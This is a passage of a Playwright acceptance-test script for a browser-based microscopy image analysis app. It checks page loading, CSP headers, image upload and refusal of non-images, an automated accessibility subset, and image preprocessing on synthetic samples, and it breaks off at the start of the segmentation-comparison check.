// node tests/acceptance.browser.mjs — STEP 13 independent acceptance examination (owner: Probe).
//
// Governing sources: docs/notes/step-13-assignment.md sections A (application), C (WebAssembly), D (IndexedDB) and
// docs/notes/masterclass-slides.md slides S1-S10. ONE named check per bullet / slide row. Each check drives the real UI in
// Playwright Chromium wherever possible and asserts the requirement directly (stored bytes, canvas pixels, worker globals,
// IndexedDB introspection) rather than trusting an earlier "tested" claim. Test images are the bundled SYNTHETIC samples
// (samples/synthetic, MIT, generated) or synthetic images generated here; synthetic scores say nothing about real microscopy.
//
//   node tests/acceptance.browser.mjs                 local: tools/serve.mjs (Netlify headers emulated) in-process
//   BASE=https://<site>.netlify.app node tests/acceptance.browser.mjs    same checks against a deployed origin (post-deploy run)
//   --only=A3,S7      run only the named checks (prerequisite checks run first when needed)
//   --no-write        do not write docs/acceptance-results*.md
// Writes docs/acceptance-results.md (local) or docs/acceptance-results-live.md (BASE). Exit code 0 only if no check FAILs
// (SKIP is not a pass: the report lists every SKIP with the command that would run it).
// Playwright and Chromium are pre-installed; nothing is installed here. Accessibility checks are an AUTOMATED SUBSET, not a WCAG audit.
import { createRequire } from 'node:module';
import { spawnSync } from 'node:child_process';
import crypto from 'node:crypto';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import zlib from 'node:zlib';
import { fileURLToPath } from 'node:url';
import { createServer, parseHeaderRules } from '../tools/serve.mjs';

const { chromium } = createRequire(import.meta.url)('playwright');
const ROOT = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '..');
const TMP = fs.mkdtempSync(path.join(os.tmpdir(), 'msrl-accept-'));
const SAMPLES = path.join(ROOT, 'samples', 'synthetic');
const argv = process.argv.slice(2);
const ONLY = (argv.find(a => a.startsWith('--only=')) || '').slice(7).split(',').filter(Boolean);
const NO_WRITE = argv.includes('--no-write');
const EXTERNAL = (process.env.BASE || '').replace(/\/+$/, '');
if (EXTERNAL && !/^https?:\/\/[^/]+$/.test(EXTERNAL)) { console.error(`BASE must be an origin such as https://example.netlify.app (got ${EXTERNAL})`); process.exit(2); }
const LIVE = !!EXTERNAL;

// ------------------------------------------------------------------------------------------------ server (in-process, with request counter + offline switch)
let srv = null, offline = false;
const serverHits = [];            // every request that reached the server: {url, offline}
const sockets = new Set();
let BASE = EXTERNAL;
if (!LIVE) {
  srv = createServer(ROOT, parseHeaderRules(fs.readFileSync(path.join(ROOT, 'netlify.toml'), 'utf8')));
  const handler = srv.listeners('request')[0];
  srv.removeAllListeners('request');
  srv.on('connection', s => { sockets.add(s); s.on('close', () => sockets.delete(s)); if (offline) s.destroy(); });
  srv.on('request', (req, res) => { serverHits.push({ url: req.url, offline }); if (offline) { req.socket.destroy(); return; } handler(req, res); });
  await new Promise(r => srv.listen(0, '127.0.0.1', r));
  BASE = `http://127.0.0.1:${srv.address().port}`;
}
const goOffline = async c => { offline = true; for (const s of sockets) s.destroy(); await c.setOffline(true); };
const goOnline = async c => { offline = false; await c.setOffline(false); };

// ------------------------------------------------------------------------------------------------ harness
const browser = await chromium.launch();
const CHROMIUM = browser.version();
const net = [];                   // every request of every context: {tag, url, method, bodyBytes}
const wsOpened = [];
const problems = [];              // console.error / pageerror / CSP violations (per tag)
const contexts = [];
const INIT = () => {
    window.__csp = [];
    document.addEventListener('securitypolicyviolation', e => window.__csp.push(`${e.violatedDirective} blocked ${e.blockedURI}`));
    window.__wasmMain = 0;
    try { for (const f of ['instantiate', 'compile', 'instantiateStreaming', 'compileStreaming']) { const o = WebAssembly[f]; if (typeof o === 'function') WebAssembly[f] = function (...a) { window.__wasmMain++; return o.apply(this, a); }; } const M0 = WebAssembly.Module; WebAssembly.Module = function (...a) { window.__wasmMain++; return new M0(...a); }; WebAssembly.Module.prototype = M0.prototype; } catch { /* no WebAssembly */ }
    const W0 = window.Worker;
    window.__workers = { created: 0, msgs: [] };
    window.Worker = class extends W0 {
      constructor(...a) {
        super(...a); window.__workers.created++;
        this.addEventListener('message', ev => { const d = ev.data; if (d && ['progress', 'result', 'ready', 'error'].includes(d.type)) window.__workers.msgs.push({ id: d.id, type: d.type, stage: d.stage || null, at: performance.now() }); });
      }
    };
  };
async function newContext(tag, opts = {}) {
  // Live runs behind an HTTPS proxy: route the context (and its APIRequestContext) through it (row 145).
  const px = process.env.HTTPS_PROXY || process.env.https_proxy;
  const viaProxy = px && !/^https?:\/\/(127\.0\.0\.1|localhost)/.test(BASE) ? { proxy: { server: px }, ignoreHTTPSErrors: true } : {};
  const context = await browser.newContext({ acceptDownloads: true, viewport: { width: 1280, height: 900 }, ...viaProxy, ...opts });
  contexts.push(context);
  await context.addInitScript(INIT);
  context.on('request', r => { let b = 0; try { const pd = r.postDataBuffer(); b = pd ? pd.length : 0; } catch { /* none */ } net.push({ tag, url: r.url(), method: r.method(), bodyBytes: b }); });
  context.on('page', p => watch(p, tag));
  return context;
}
function watch(p, tag) {
  p.on('console', m => { if (m.type() === 'error' && !/example\.invalid/.test(m.text())) problems.push(`[${tag}] console.error: ${m.text()}`); });
  p.on('pageerror', e => problems.push(`[${tag}] pageerror: ${e.message}`));
  p.on('websocket', w => wsOpened.push(`[${tag}] ${w.url()}`));
  p.setDefaultTimeout(60000);
}
const assert = (c, m) => { if (!c) throw new Error(m); };
class Skip extends Error {}
const skip = reason => { throw new Skip(reason); };
const results = new Map();
const checks = [];
const state = {};                 // facts handed from one check to a later one
function check(id, title, fn, { needs = [] } = {}) { checks.push({ id, title, fn, needs }); }
async function runChecks() {
  const want = ONLY.length ? new Set(ONLY) : null;
  const closure = new Set();
  const add = id => { if (closure.has(id)) return; closure.add(id); const c = checks.find(x => x.id === id); if (c) c.needs.forEach(add); };
  for (const c of checks) if (!want || want.has(c.id)) add(c.id);
  for (const c of checks) {
    if (!closure.has(c.id)) continue;
    const t0 = Date.now();
    const bad = c.needs.filter(n => results.get(n) && results.get(n).status === 'FAIL');
    let r;
    try {
      const ev = await c.fn();
      r = { status: 'PASS', evidence: String(ev || '') };
    } catch (e) {
      if (e instanceof Skip) r = { status: 'SKIP', evidence: e.message };
      else r = { status: 'FAIL', evidence: String(e && e.message || e).split('\n')[0], detail: String(e && e.stack || e).split('\n').slice(0, 7).join('\n'), prereqFailed: bad };
    }
    if (r.status === 'FAIL' && process.env.ACCEPT_SHOTS && pageA) { try { fs.mkdirSync(process.env.ACCEPT_SHOTS, { recursive: true }); await pageA.screenshot({ path: path.join(process.env.ACCEPT_SHOTS, `fail-${c.id}.png`) }); r.detail += '\n  page text: ' + (await pageA.locator('#view').innerText()).replace(/\s+/g, ' ').slice(0, 600); } catch { /* best effort */ } }
    r.id = c.id; r.title = c.title; r.secs = (Date.now() - t0) / 1000;
    results.set(c.id, r);
    console.log(`${r.status}  ${c.id}  ${c.title}  (${r.secs.toFixed(1)} s)\n        ${r.evidence}`);
    if (r.status === 'FAIL') console.log('        ' + r.detail.split('\n').slice(1).join('\n        ') + (bad.length ? `\n        (prerequisite check failed earlier: ${bad.join(', ')})` : ''));
  }
}

// ------------------------------------------------------------------------------------------------ page helpers (one "app" per page)
const sha256File = f => crypto.createHash('sha256').update(fs.readFileSync(f)).digest('hex');
const sha256Buf = b => crypto.createHash('sha256').update(b).digest('hex');
function appOn(page) {
  const goto = async (hash = '') => { await page.goto(`${BASE}/${hash}`); await page.waitForSelector('#view:not([aria-busy="true"])', { timeout: 20000 }); };
  const route = async hash => { await page.evaluate(h => { location.hash = h; }, hash); await page.waitForFunction(() => document.querySelector('#view:not([aria-busy="true"])') && document.querySelector('#view h1'), null, { timeout: 20000 }); };
  const waitReady = (t = 90000) => page.waitForFunction(() => ['ready', 'storage', 'completed'].includes(document.getElementById('status-pill').dataset.state), null, { timeout: t });
  const dbCall = (fn, arg) => page.evaluate(fn, arg);
  const imageByName = async name => (await dbCall(async () => { const db = await import('/js/db.js'); const out = []; for (const p of await db.listProjects()) for (const i of await db.listImages(p.id)) out.push({ id: i.id, name: i.name, projectId: i.projectId, sha256: i.sha256 }); return out; })).find(i => i.name === name);
  const worker = () => page.workers().find(w => w.url().includes('vision.worker.js'));
  /** Click "Run analysis" and wait for THAT job's result (a progress message followed by a result, after the click) and a ready engine. */
  async function runAnalysis(timeout = 120000, { afterFailure = false } = {}) {
    if (!afterFailure) await waitReady(timeout);   // after a reported failure the pill keeps showing Error until the user acts (Run again / Restart): that click is the acknowledgement
    const n0 = await page.evaluate(() => window.__workers.msgs.length);
    const started = n => page.waitForFunction(k => window.__workers.msgs.slice(k).some(x => x.type === 'progress'), n, { timeout: 5000 }).then(() => true, () => false);
    // a click swallowed by a still-settling control (focus/blur re-render) is retried once: the contract is "one analysis per call"
    for (let attempt = 0; attempt < 3; attempt++) {
      await page.getByRole('button', { name: 'Run analysis' }).click();
      if (await started(n0)) break;
      if (attempt === 2) throw new Error('Run analysis did not start a worker job after 3 clicks');
    }
    await page.waitForFunction(n => { const m = window.__workers.msgs; const i = m.findIndex((x, k) => k >= n && x.type === 'progress'); return i >= 0 && m.slice(i).some(x => x.type === 'result'); }, n0, { timeout });
    await waitReady(timeout);
    await page.locator('[data-testid="object-count"]').waitFor({ timeout });
    return Number((await page.locator('[data-testid="object-count"]').innerText()).replace(/,/g, ''));
  }
  async function download(clickFn) {
    const [dl] = await Promise.all([page.waitForEvent('download', { timeout: 120000 }), clickFn()]);
    const file = path.join(TMP, `${crypto.randomBytes(4).toString('hex')}-${dl.suggestedFilename()}`);
    await dl.saveAs(file); return file;
  }
  async function exportProjectViaUI(name) {
    await route('#/archive');
    await page.getByRole('button', { name: `Export project ${name}` }).first().click();   // an imported copy (A4) carries the same name; the original is listed first
    const dlg = page.getByRole('dialog'); await dlg.waitFor();
    state.lastExportDialog = await dlg.innerText();
    const file = await download(() => dlg.getByRole('button', { name: 'Export', exact: true }).click());
    await page.keyboard.press('Escape').catch(() => {});
    return file;
  }
  return { page, goto, route, waitReady, dbCall, imageByName, worker, runAnalysis, download, exportProjectViaUI };
}
/** SYNTHETIC 8-bit greyscale PNG (colour type 0) from a raw grey buffer, built with zlib (no canvas, no dependency). */
function makePngGrey(w, h, grey) {
  const raw = Buffer.alloc((w + 1) * h);
  for (let y = 0; y < h; y++) { raw[y * (w + 1)] = 0; Buffer.from(grey.buffer, grey.byteOffset + y * w, w).copy(raw, y * (w + 1) + 1); }
  const crcT = (() => { const t = new Uint32Array(256); for (let n = 0; n < 256; n++) { let c = n; for (let k = 0; k < 8; k++) c = c & 1 ? 0xedb88320 ^ (c >>> 1) : c >>> 1; t[n] = c >>> 0; } return t; })();
  const crc = b => { let c = 0xffffffff; for (const x of b) c = crcT[(c ^ x) & 255] ^ (c >>> 8); return (c ^ 0xffffffff) >>> 0; };
  const chunk = (type, data) => { const len = Buffer.alloc(4); len.writeUInt32BE(data.length); const td = Buffer.concat([Buffer.from(type), data]); const cr = Buffer.alloc(4); cr.writeUInt32BE(crc(td)); return Buffer.concat([len, td, cr]); };
  const ihdr = Buffer.alloc(13); ihdr.writeUInt32BE(w, 0); ihdr.writeUInt32BE(h, 4); ihdr[8] = 8; ihdr[9] = 0;
  return Buffer.concat([Buffer.from([137, 80, 78, 71, 13, 10, 26, 10]), chunk('IHDR', ihdr), chunk('IDAT', zlib.deflateSync(raw, { level: 1 })), chunk('IEND', Buffer.alloc(0))]);
}
const makePng = (w, h, fn) => { const g = new Uint8Array(w * h); for (let y = 0; y < h; y++) for (let x = 0; x < w; x++) g[y * w + x] = fn(x, y); return makePngGrey(w, h, g); };
/** SYNTHETIC test image: dark background (20) with `n` deterministic bright discs (200, LCG) written as a greyscale PNG. */
function writeDiscPng(file, size, n, seed = 7) {
  let s = seed >>> 0; const rnd = () => (s = (Math.imul(s, 1664525) + 1013904223) >>> 0) / 4294967296;
  const g = new Uint8Array(size * size).fill(20);
  for (let k = 0; k < n; k++) {
    const cx = 30 + rnd() * (size - 60), cy = 30 + rnd() * (size - 60), r = 8 + rnd() * 8;
    for (let y = Math.floor(cy - r); y <= cy + r; y++) for (let x = Math.floor(cx - r); x <= cx + r; x++) if ((x - cx) ** 2 + (y - cy) ** 2 <= r * r) g[y * size + x] = 200;
  }
  fs.writeFileSync(file, makePngGrey(size, size, g));
  return file;
}

// ================================================================================================ A. APPLICATION
let ctxA, pageA, A;
async function ensureMain() {
  if (ctxA) return;
  ctxA = await newContext('main'); pageA = await ctxA.newPage(); A = appOn(pageA);
  state.mainTag = 'main';
}

check('A1', 'Application opens successfully in Chrome (Chromium; live Netlify URL only when BASE is given)', async () => {
  await ensureMain();
  const t0 = Date.now();
  const resp = await pageA.goto(`${BASE}/`);
  assert(resp && resp.status() === 200, `HTTP status ${resp && resp.status()}`);
  await pageA.waitForSelector('#view:not([aria-busy="true"])', { timeout: 20000 });
  await A.waitReady();
  const ua = await pageA.evaluate(() => navigator.userAgent);
  assert(/Chrome\/\d+/.test(ua), `user agent is a Chrome-family browser: ${ua}`);
  assert((await pageA.locator('h1').innerText()) === 'Projects', 'Projects h1 rendered');
  assert((await pageA.title()).includes('MicroScope Research Lab'), 'document title');
  const label = await pageA.locator('#status-pill').innerText();
  assert(/Ready|Storage/.test(label), `engine pill "${label}"`);
  const csp = await pageA.evaluate(() => window.__csp);
  assert(csp.length === 0, `CSP violations: ${csp.join('; ')}`);
  assert(problems.filter(p => p.startsWith('[main]')).length === 0, `console problems: ${problems.join(' | ')}`);
  const hdr = resp.headers();
  assert(/wasm-unsafe-eval/.test(hdr['content-security-policy'] || '') || /default-src 'self'/.test(hdr['content-security-policy'] || ''), `CSP header present: ${hdr['content-security-policy']}`);
  state.firstLoadMs = Date.now() - t0;
  return `${LIVE ? 'LIVE ' + BASE : 'local emulation of Netlify headers (tools/serve.mjs)'}; ${CHROMIUM} headless (Playwright's Chromium, not the branded Chrome app); loaded + engine Ready in ${(state.firstLoadMs / 1000).toFixed(1)} s; 0 CSP violations, 0 console errors`;
});

check('A1-live', 'Live Netlify deployment opens in Chrome (post-deploy)', async () => {
  if (!LIVE) skip('NOT DEPLOYED (owner instruction: no Netlify deploy until the final checklist). After deploy run: BASE=https://<your-site>.netlify.app node tests/acceptance.browser.mjs && node tools/check-headers.mjs --base https://<your-site>.netlify.app   (the same A/C/D/S checks run against the live origin)');
  const r = await ctxA.request.get(`${BASE}/`);
  assert(r.ok(), `GET / -> ${r.status()}`);
  return `live origin ${BASE} responded ${r.status()}`;
}, { needs: ['A1'] });


check('A3', 'Microscopy images can be uploaded (PNG and JPEG through the real file input; bytes stored; non-images refused)', async () => {
  await ensureMain();
  await A.goto('#/');
  await pageA.getByRole('button', { name: 'New project' }).first().click();
  const dlg = pageA.getByRole('dialog', { name: 'New project' }); await dlg.waitFor();
  await dlg.getByLabel(/^Name/).fill('Acceptance A');
  await dlg.getByRole('button', { name: 'Create' }).click();
  await pageA.waitForURL(/#\/project\//);
  state.pid = decodeURIComponent(pageA.url().split('#/project/')[1]);
  const png = path.join(SAMPLES, 'touching_s1.png'), jpg = path.join(SAMPLES, 'jpeg-artifact_s1.jpg');
  await pageA.locator('input[type=file]').first().setInputFiles([png, jpg]);
  await pageA.getByRole('link', { name: 'touching_s1.png' }).first().waitFor({ timeout: 30000 });
  await pageA.getByRole('link', { name: 'jpeg-artifact_s1.jpg' }).first().waitFor({ timeout: 30000 });
  const rows = await A.dbCall(async pid => { const db = await import('/js/db.js'); return Promise.all((await db.listImages(pid)).map(async i => ({ name: i.name, type: i.type, size: i.size, sha: i.sha256, w: i.width, h: i.height, bytes: new Uint8Array(await i.blob.arrayBuffer()).length }))); }, state.pid);
  const byName = Object.fromEntries(rows.map(r => [r.name, r]));
  assert(byName['touching_s1.png'] && byName['touching_s1.png'].type === 'image/png' && byName['touching_s1.png'].w === 512, `PNG stored: ${JSON.stringify(byName['touching_s1.png'])}`);
  assert(byName['jpeg-artifact_s1.jpg'] && byName['jpeg-artifact_s1.jpg'].type === 'image/jpeg' && byName['jpeg-artifact_s1.jpg'].h === 512, `JPEG stored: ${JSON.stringify(byName['jpeg-artifact_s1.jpg'])}`);
  assert(byName['touching_s1.png'].bytes === fs.statSync(png).size && byName['jpeg-artifact_s1.jpg'].bytes === fs.statSync(jpg).size, 'stored byte lengths equal the files on disk');
  // a non-image file is refused with a message and nothing is stored
  const txt = path.join(TMP, 'not-an-image.png'); fs.writeFileSync(txt, 'this is plain text, not a PNG');
  await pageA.locator('input[type=file]').first().setInputFiles(txt);
  await pageA.waitForFunction(() => /not an image|could not|not imported|unsupported|not a valid/i.test(document.querySelector('#view').innerText), null, { timeout: 15000 });
  const after = await A.dbCall(async pid => (await (await import('/js/db.js')).listImages(pid)).length, state.pid);
  assert(after === 2, `corrupt "PNG" refused, image count stays 2 (got ${after})`);
  state.touchId = byName['touching_s1.png'] && (await A.imageByName('touching_s1.png')).id;
  return `PNG ${byName['touching_s1.png'].size} B (512x512) + JPEG ${byName['jpeg-artifact_s1.jpg'].size} B (512x512) imported via <input type=file>; stored byte lengths == files on disk; a text file named .png is refused (count stays 2)`;
}, { needs: ['A1'] });

check('A2', 'Interface is polished and accessible (AUTOMATED SUBSET: landmarks, names, keyboard, focus, reflow, dark mode, contrast tokens; NOT a WCAG audit)', async () => {
  await ensureMain();
  const issues = [];
  const must = (c, m) => { if (!c) issues.push(m); };
  const routes = ['#/', `#/project/${state.pid}`, `#/analyze/${state.touchId}`, `#/compare/${state.touchId}`, `#/edges/${state.touchId}`, `#/morphometry/${state.touchId}`, `#/qc/${state.pid}`, `#/quant/${state.pid}`, `#/validate/${state.touchId}`, '#/archive', '#/learn/about', '#/resources', '#/troubleshooting'];
  const unnamed = [], dupIds = [], h1s = [], landmarkBad = [], reflowBad = [];
  const audit = () => pageA.evaluate(() => {
    const vis = el => { const cs = getComputedStyle(el); const r = el.getBoundingClientRect(); return cs.visibility !== 'hidden' && cs.display !== 'none' && (r.width > 0 || r.height > 0) && !el.closest('[hidden],[aria-hidden="true"]'); };
    const textOf = id => { const e = document.getElementById(id); return e ? e.textContent : ''; };
    const nameOf = el => {
      let n = el.getAttribute('aria-label') || '';
      if (!n && el.getAttribute('aria-labelledby')) n = el.getAttribute('aria-labelledby').split(/\s+/).map(textOf).join(' ');
      if (!n && el.labels && el.labels.length) n = [...el.labels].map(l => l.textContent).join(' ');
      if (!n && /^(INPUT)$/.test(el.tagName) && ['button', 'submit'].includes(el.type)) n = el.value;
      if (!n) n = el.textContent;
      if (!n) { const im = el.querySelector('img[alt],[aria-label]'); n = im ? (im.getAttribute('alt') || im.getAttribute('aria-label')) : ''; }
      if (!n) n = el.getAttribute('title') || '';
      return n.trim();
    };
    const sel = 'button, a[href], input:not([type=hidden]), select, textarea, summary, [role=button], [role=radio], [role=tab], [role=menuitem], [role=checkbox], [role=slider]';
    const bad = [...document.querySelectorAll(sel)].filter(vis).filter(e => !nameOf(e)).map(e => `${e.tagName.toLowerCase()}${e.id ? '#' + e.id : ''}.${String(e.className).split(' ')[0]}`);
    const ids = {}; for (const e of document.querySelectorAll('[id]')) ids[e.id] = (ids[e.id] || 0) + 1;
    const dups = Object.keys(ids).filter(k => ids[k] > 1);
    const canv = [...document.querySelectorAll('canvas')].filter(c => vis(c) && !c.getAttribute('aria-label') && !c.closest('[aria-label],[role=img]')).length;
    const imgs = [...document.querySelectorAll('img')].filter(i => vis(i) && !i.hasAttribute('alt')).length;
    return { bad, dups, h1: document.querySelectorAll('h1').length, lm: { banner: !!document.querySelector('header'), nav: !!document.querySelector('nav[aria-label]'), main: !!document.querySelector('main'), footer: !!document.querySelector('footer'), status: !!document.querySelector('[role=status]'), alert: !!document.querySelector('[role=alert]') }, canv, imgs, lang: document.documentElement.lang, w: document.documentElement.scrollWidth, iw: window.innerWidth };
  });
  let canvBad = 0, imgBad = 0;
  for (const r of routes) {
    await A.route(r); await pageA.waitForTimeout(150);
    const a = await audit();
    if (a.bad.length) unnamed.push(`${r}: ${a.bad.slice(0, 4).join(', ')}`);
    if (a.dups.length) dupIds.push(`${r}: ${a.dups.join(',')}`);
    h1s.push(a.h1); if (a.h1 !== 1) landmarkBad.push(`${r}: ${a.h1} h1`);
    for (const [k, v] of Object.entries(a.lm)) if (!v) landmarkBad.push(`${r}: no ${k}`);
    canvBad += a.canv; imgBad += a.imgs;
    must(a.lang === 'en', 'html lang attribute set');
  }
  must(!unnamed.length, `interactive elements without an accessible name: ${unnamed.join(' | ')}`);
  must(!dupIds.length, `duplicate ids: ${dupIds.join(' | ')}`);
  must(!landmarkBad.length, `landmark / heading problems: ${landmarkBad.join(' | ')}`);
  must(canvBad === 0 && imgBad === 0, `visible canvas without a name: ${canvBad}; img without alt: ${imgBad}`);
  // keyboard: the app moves focus to the h1 on load (so forward Tab starts in the content); the skip link must still be
  // reachable (Shift+Tab / focus), show a focus indicator and move focus to the h1 on Enter.
  await A.goto('#/');
  const initial = await pageA.evaluate(() => document.activeElement.tagName);
  for (let i = 0; i < 60 && (await pageA.evaluate(() => document.activeElement.id)) !== 'skip-link'; i++) await pageA.keyboard.press('Tab');   // the skip link is reached by Tab after the page's own controls
  const first = await pageA.evaluate(() => { const e = document.activeElement; const cs = getComputedStyle(e); return { id: e.id, outline: cs.outlineStyle + ' ' + cs.outlineWidth, shadow: cs.boxShadow }; });
  must(first.id === 'skip-link', `skip link focusable (got ${first.id})`);
  must(!/^none/.test(first.outline) || first.shadow !== 'none', `visible focus indicator on skip link: ${JSON.stringify(first)}`);
  await pageA.keyboard.press('Enter');
  must((await pageA.evaluate(() => document.activeElement.tagName)) === 'H1', 'skip link moves focus to the h1');
  await pageA.locator('[data-nav="projects"]').focus();
  let focusStyled = 0, tabs = 0;
  for (let i = 0; i < 14; i++) { await pageA.keyboard.press('Tab'); const st = await pageA.evaluate(() => { const e = document.activeElement; if (!e || e === document.body) return null; const cs = getComputedStyle(e); return !/^none/.test(cs.outlineStyle) || cs.boxShadow !== 'none'; }); if (st === null) continue; tabs++; if (st) focusStyled++; }
  must(tabs >= 10 && focusStyled === tabs, `focus indicator on ${focusStyled}/${tabs} consecutive Tab stops`);
  // slider operable by keyboard (Edge Lab high threshold): ArrowRight raises the value
  await A.route(`#/edges/${state.touchId}`); await pageA.waitForFunction(() => { const e = document.querySelector('[data-testid=edge-state]'); return e && e.dataset.run === 'done'; }); await pageA.locator('#edge-high').focus();
  const v0 = Number(await pageA.locator('#edge-high').inputValue()); await pageA.keyboard.press('ArrowRight');
  must(Number(await pageA.locator('#edge-high').inputValue()) === v0 + 1, 'range input responds to ArrowRight');
  // reflow at 320 css px on every route (WCAG 1.4.10)
  await pageA.setViewportSize({ width: 320, height: 800 });
  for (const r of routes) { await A.route(r); await pageA.waitForTimeout(100); const w = await pageA.evaluate(() => ({ sw: document.documentElement.scrollWidth, iw: window.innerWidth })); if (w.sw > w.iw + 1) reflowBad.push(`${r}: ${w.sw} > ${w.iw}`); }
  await pageA.setViewportSize({ width: 1280, height: 900 });
  must(!reflowBad.length, `horizontal scroll at 320 px: ${reflowBad.join(' | ')}`);
  // dark mode and reduced motion are honoured
  const lum = c => { const m = /rgba?\((\d+), (\d+), (\d+)/.exec(c); return (0.2126 * m[1] + 0.7152 * m[2] + 0.0722 * m[3]) / 255; };
  await pageA.emulateMedia({ colorScheme: 'light', reducedMotion: 'no-preference' }); await A.route('#/');
  const light = await pageA.evaluate(() => ({ bg: getComputedStyle(document.body).backgroundColor, fg: getComputedStyle(document.body).color }));
  await pageA.emulateMedia({ colorScheme: 'dark' }); await pageA.waitForTimeout(200);
  const dark = await pageA.evaluate(() => ({ bg: getComputedStyle(document.body).backgroundColor, fg: getComputedStyle(document.body).color }));
  must(lum(light.bg) > 0.8 && lum(light.fg) < 0.3, `light theme colours ${JSON.stringify(light)}`);
  must(lum(dark.bg) < 0.2 && lum(dark.fg) > 0.7, `dark theme colours ${JSON.stringify(dark)}`);
  await pageA.screenshot({ path: path.join(TMP, 'a2-dark.png') });
  await pageA.emulateMedia({ colorScheme: 'light', reducedMotion: 'reduce' }); await pageA.waitForTimeout(100);
  const dur = await pageA.evaluate(() => { const e = document.querySelector('.btn, .nav__link'); return e ? getComputedStyle(e).transitionDuration : '0s'; });
  const reduced = dur.split(',').every(d => parseFloat(d) <= 0.011);
  await pageA.emulateMedia({ reducedMotion: 'no-preference' });
  // contrast tool over the design tokens (WCAG 2.2 AA pairs, both themes)
  const cc = spawnSync(process.execPath, [path.join(ROOT, 'tools', 'contrast-check.mjs')], { encoding: 'utf8' });
  must(cc.status === 0, `tools/contrast-check.mjs exited ${cc.status}: ${(cc.stdout + cc.stderr).split('\n').filter(l => /FAIL/.test(l)).slice(0, 3).join(' | ')}`);
  const ccSummary = (cc.stdout.trim().split('\n').filter(l => /pass|PASS|checks/i.test(l)).pop() || '').trim();
  assert(!issues.length, `${issues.length} accessibility-subset problem(s): ${issues.join(' || ')}`);
  return `${routes.length} routes (initial focus after load: ${initial}, by design): every visible control has an accessible name, one h1 each, banner/nav/main/footer/status/alert landmarks, no duplicate ids; skip link first + visible focus on ${focusStyled}/${tabs} Tab stops; slider operable by keyboard; no horizontal scroll at 320 px; light and dark themes differ as expected; reduced-motion transitions ${reduced ? 'disabled' : 'NOT disabled (informational, WCAG 2.3.3 is AAA)'}; contrast tool exit 0 (${ccSummary}). NOT a WCAG audit: no screen-reader run, no manual review of reading order, language of parts, zoom 200%/400% beyond 320 px reflow.`;
}, { needs: ['A3'] });


check('X0', 'Setup: bundled SYNTHETIC samples added through the "Add samples" button (exact ground-truth masks attached)', async () => {
  await A.route(`#/project/${state.pid}`);
  await pageA.getByRole('button', { name: 'Add samples' }).click();
  await pageA.getByRole('link', { name: 'baseline_s1.png' }).first().waitFor({ timeout: 90000 });
  const touch = (await A.imageByName('touching_s1.png')).id;
  // touching_s1.png was uploaded by hand in A3 (no reference): attach its exact SYNTHETIC mask through the Validate page's "Import a PNG mask" input
  await A.route(`#/validate/${touch}`);
  await pageA.locator('#val-file').setInputFiles(path.join(SAMPLES, 'touching_s1_labels.png'));
  await pageA.locator('#view').getByText(/^Reference imported/).waitFor({ timeout: 20000 });
  const n = await A.dbCall(async pid => { const db = await import('/js/db.js'); const imgs = await db.listImages(pid); let anns = 0; for (const i of imgs) anns += (await db.listAnnotations(i.id)).length; return { imgs: imgs.length, anns, syn: imgs.filter(i => i.metadata.synthetic === true).length }; }, state.pid);
  assert(n.imgs >= 10 && n.anns >= 9 && n.syn >= 8, `samples imported: ${JSON.stringify(n)}`);
  for (const f of ['baseline_s1.png', 'dense_s1.png', 'sparse_s1.png', 'noisy_s1.png', 'blurred_s1.png', 'very-noisy_s1.png', 'touching_s1.png']) state['id:' + f] = (await A.imageByName(f)).id;
  return `${n.imgs} images, ${n.anns} reference masks (8 from the samples button, 1 imported by hand through the Validate PNG input), ${n.syn} flagged synthetic (labelled SYNTHETIC in the UI)`;
}, { needs: ['A3'] });

check('A5', 'Image preprocessing works (known input: no smoothing + no background == grey original; Gaussian smooths; top-hat removes background)', async () => {
  await A.route(`#/analyze/${state['id:noisy_s1.png']}`); await A.waitReady();
  await pageA.getByText('Advanced parameters').click();
  const pixelStats = () => pageA.evaluate(() => {
    const read = sel => { const c = document.querySelector(sel); const d = c.getContext('2d').getImageData(0, 0, c.width, c.height).data; const n = c.width * c.height, L = new Float32Array(n); for (let i = 0; i < n; i++) L[i] = 0.299 * d[4 * i] + 0.587 * d[4 * i + 1] + 0.114 * d[4 * i + 2]; return { w: c.width, h: c.height, L }; };
    const b = read('.viewer__layer--before'), a = read('.viewer__layer--after');
    let maxDiff = 0, sumDiff = 0, grad = 0, mean = 0; const n = a.L.length;
    for (let i = 0; i < n; i++) { const d = Math.abs(a.L[i] - b.L[i]); if (d > maxDiff) maxDiff = d; sumDiff += d; mean += a.L[i]; if (i % a.w < a.w - 1) grad += Math.abs(a.L[i + 1] - a.L[i]); }
    return { same: a.w === b.w && a.h === b.h, w: a.w, maxDiff, meanDiff: sumDiff / n, grad: grad / n, mean: mean / n };
  });
  const setSel = async (label, value) => { await pageA.getByLabel(label, { exact: true }).selectOption(value); };
  await setSel('Background correction', 'none'); await setSel('Smoothing method', 'none');
  await A.runAnalysis(); await pageA.getByRole('radio', { name: 'Processed' }).click();
  const none = await pixelStats();
  assert(none.same && none.maxDiff <= 1.5, `with smoothing=None and background=None the processed image must equal the grey original (max |diff| ${none.maxDiff.toFixed(2)})`);
  await setSel('Smoothing method', 'gaussian'); await pageA.getByLabel('Smoothing (σ) (px)', { exact: true }).fill('3');
  await A.runAnalysis(); await pageA.getByRole('radio', { name: 'Processed' }).click();
  const gauss = await pixelStats();
  assert(gauss.meanDiff > 0.5 && gauss.grad < 0.6 * none.grad, `Gaussian sigma 3 must change pixels and reduce high-frequency energy: mean |gradient| ${none.grad.toFixed(2)} -> ${gauss.grad.toFixed(2)}, mean |diff| ${gauss.meanDiff.toFixed(2)}`);
  await setSel('Smoothing method', 'none'); await setSel('Background correction', 'tophat');
  await A.runAnalysis(); await pageA.getByRole('radio', { name: 'Processed' }).click();
  const th = await pixelStats();
  assert(th.meanDiff > 1 && th.mean < none.mean - 1, `top-hat background correction must change pixels and lower the mean level: ${none.mean.toFixed(1)} -> ${th.mean.toFixed(1)}`);
  return `SYNTHETIC noisy_s1.png, processed canvas vs original canvas: none/none max|diff| ${none.maxDiff.toFixed(2)} (identity within rounding); Gaussian(3) mean |gradient| ${none.grad.toFixed(2)} -> ${gauss.grad.toFixed(2)} (${(100 * gauss.grad / none.grad).toFixed(0)}%); top-hat mean grey ${none.mean.toFixed(1)} -> ${th.mean.toFixed(1)}`;
}, { needs: ['X0'] });

check('A6', 'At least three scientifically appropriate segmentation approaches are implemented AND compared (Compare page, UI)', async () => {
  await A.route(`#/compare/${state['id:touching_s1.png']}`); await A.waitReady();
